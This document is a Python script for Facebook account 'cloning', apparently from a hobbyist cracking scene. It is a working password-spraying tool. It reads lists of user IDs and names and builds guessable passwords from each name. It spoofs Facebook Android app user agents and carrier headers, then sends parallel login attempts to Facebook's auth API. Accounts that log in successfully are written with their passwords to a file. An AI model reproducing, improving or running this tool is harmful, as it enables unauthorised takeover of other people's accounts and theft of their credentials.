# Jerry Brand New Script 2025
from os import path
import requests, random, uuid, string, hashlib, json
import os, base64, zlib, pip, urllib, urllib3
import platform, math, smtplib
import time, re, sys, subprocess
from concurrent.futures import ThreadPoolExecutor as tred

# --- Modules Installation ---
try:
    import requests
except ModuleNotFoundError:
    print('\n Installing missing modules ...')
    os.system('pip install requests futures > /dev/null')

# --- Global Variables ---
loop = 0
oks = []
cps = []

# --- Latest 2025 User Agent Generator (Redmi 14C & Samsung S24) ---
def SIM1():
    # Aapka Redmi 14C aur latest Samsung models 
    android_models = [
        ("SM-S928B", "samsung", "14"),       # Galaxy S24 Ultra
        ("2409CPN10G", "Redmi", "14"),      # Redmi 14C (Your Device)
        ("SM-A556E", "samsung", "14"),      # Galaxy A55
        ("SM-S918B", "samsung", "13"),      # Galaxy S23 Ultra
        ("2312DRA50G", "Redmi", "13"),      # Redmi Note 13
        ("SM-G998B", "samsung", "13"),      # Galaxy S21 Ultra
    ]
    
    model, brand, ver = random.choice(android_models)
    # 2025 Chrome versions
    chrome_ver = f"{random.randint(120,125)}.0.{random.randint(6000,6500)}.{random.randint(100,150)}"
    # Latest Facebook App Versions
    fbav = f"{random.randint(440,450)}.0.0.{random.randint(10,50)}.{random.randint(100,150)}"
    fbbv = str(random.randint(550000000, 600000000))
    
    ua = (
        f"Mozilla/5.0 (Linux; Android {ver}; {model} Build/UP1A.{random.randint(230000,240000)}.001; wv) "
        f"AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 "
        f"Chrome/{chrome_ver} Mobile Safari/537.36 "
        f"[FBAN/FB4A;FBAV/{fbav};FBBV/{fbbv};FBDV/{model};"
        f"FBMF/{brand};FBBD/{brand};FBSV/{ver};FBOP/1;FBCR/{random.choice(['Jazz','Zong','Telenor','Ufone'])}]"
    )
    return ua

# --- Branding Logo ---
logo=("""\033[1;32m
╱╱╭┳━━━┳━━━┳━━━┳╮╱╱╭╮
╱╱┃┃╭━━┫╭━╮┃╭━╮┃╰╮╭╯┃
╱╱┃┃╰━━┫╰━╯┃╰━╯┣╮╰╯╭╯
╭╮┃┃╭━━┫╭╮╭┫╭╮╭╯╰╮╭╯
┃╰╯┃╰━━┫┃┃╰┫┃┃╰╮╱┃┃
╰━━┻━━━┻╯╰━┻╯╰━╯╱╰╯
-------------------------------------------
 𝗔𝗨𝗧𝗛𝗢𝗥   : Jerry Brand 🔥😈
 𝗗𝗘𝗩𝗜𝗖𝗘   : Redmi 14C Optimized
 𝗦𝗧𝗔𝗧𝗨𝗦    : Fast API (Updated 2025)
 𝗩𝗘𝗥𝗦𝗜𝗢𝗡  : 4.0
--------------------------------------------""")

def linex():
    print('\033[1;32m--------------------------------------------')

def clear():
    os.system('clear')
    print(logo)

# --- Main Menu ---
def menu():
    try:
        clear()
        print(' [1] File Cloning (Old Command Style) \n [2] Random Cloning \n [0] Exit ')
        linex()
        xd = input('\033[1;33m[?] Choice : ')
        if xd in ['1','01']:
            file_cloning()
        elif xd == '0':
            exit()
        else:
            menu()
    except Exception as e:
        print(e)

# --- File Cloning Logic ---
def file_cloning():
    clear()
    file = input('\033[1;33m[-] Enter File Path : ')
    try:
        fo = open(file,'r').read().splitlines()
    except FileNotFoundError:
        print(' File not found! ')
        time.sleep(2)
        menu()
    
    clear()
    print(' [1] Method 2025 (Fast API)')
    linex()
    mthd = input('\033[1;32m[?] Choose : ')
    
    linex()
    print(' [1] Auto Password\n [2] Manual Password')
    linex()
    ppp = input('\033[1;32m[?] Choose : ')
    
    # Common password list
    plist = ['first last', 'first123', 'first12345', 'first786', 'firstlast', 'first12', '786786']
    
    with tred(max_workers=30) as crack_submit:
        clear()
        print(f' Total IDs : {len(fo)}')
        print("\033[1;33m Cloning Started... [Airplane Mode Recommended]")
        linex()                                        
        for user in fo:
            try:
                ids, names = user.split('|')
                crack_submit.submit(api_crack, ids, names, plist)
            except:pass

# --- Fast API Crack Method ---
def api_crack(ids, names, plist):
    global loop, oks, cps
    sys.stdout.write(f'\r \033[1;37m[JERRY] {loop}|\033[1;32mOK:{len(oks)} \r')
    sys.stdout.flush()
    
    fn = names.split(' ')[0].lower()
    try:
        ln = names.split(' ')[1].lower()
    except:
        ln = fn
        
    for pw in plist:
        # Password formatting
        pas = pw.replace('first', fn).replace('last', ln).replace('firstlast', fn+ln)
        ua = SIM1()
        
        # New 2025 Headers
        head = {
            "User-Agent": ua,
            "Content-Type": "application/x-www-form-urlencoded",
            "Host": "graph.facebook.com",
            "X-FB-Net-HNI": str(random.randint(20000, 40000)),
            "X-FB-SIM-HNI": str(random.randint(20000, 40000)),
            "X-FB-Connection-Type": "MOBILE.LTE",
            "X-FB-HTTP-Engine": "Liger",
            "X-FB-Client-IP": "True",
            "X-FB-Server-Cluster": "True",
            "Accept-Encoding": "gzip, deflate",
        }
        
        data = {
            "adid": str(uuid.uuid4()),
            "format": "json",
            "device_id": str(uuid.uuid4()),
            "email": ids,
            "password": pas,
            "generate_analytics_claims": "1",
            "credentials_type": "password",
            "source": "login",
            "method": "auth.login",
            "enroll_misauth": "false",
            "generate_session_cookies": "1",
            "generate_machine_id": "1",
        }
        
        try:
            url = "https://b-graph.facebook.com/auth/login"
            res = requests.post(url, data=data, headers=head).json()
            
            if "session_key" in res:
                print(f'\r\r\033[1;32m [JERRY-OK] {ids} | {pas} \033[1;37m')
                open('/sdcard/Jerry-OK.txt', 'a').write(ids+'|'+pas+'\n')
                oks.append(ids)
                break
            elif "error" in res and "User must utilize their password" in str(res):
                # CP IDs logic can be added here
                break
        except requests.exceptions.ConnectionError:
            time.sleep(10)
        except:pass
    
    loop += 1

if __name__ == '__main__':
    menu()
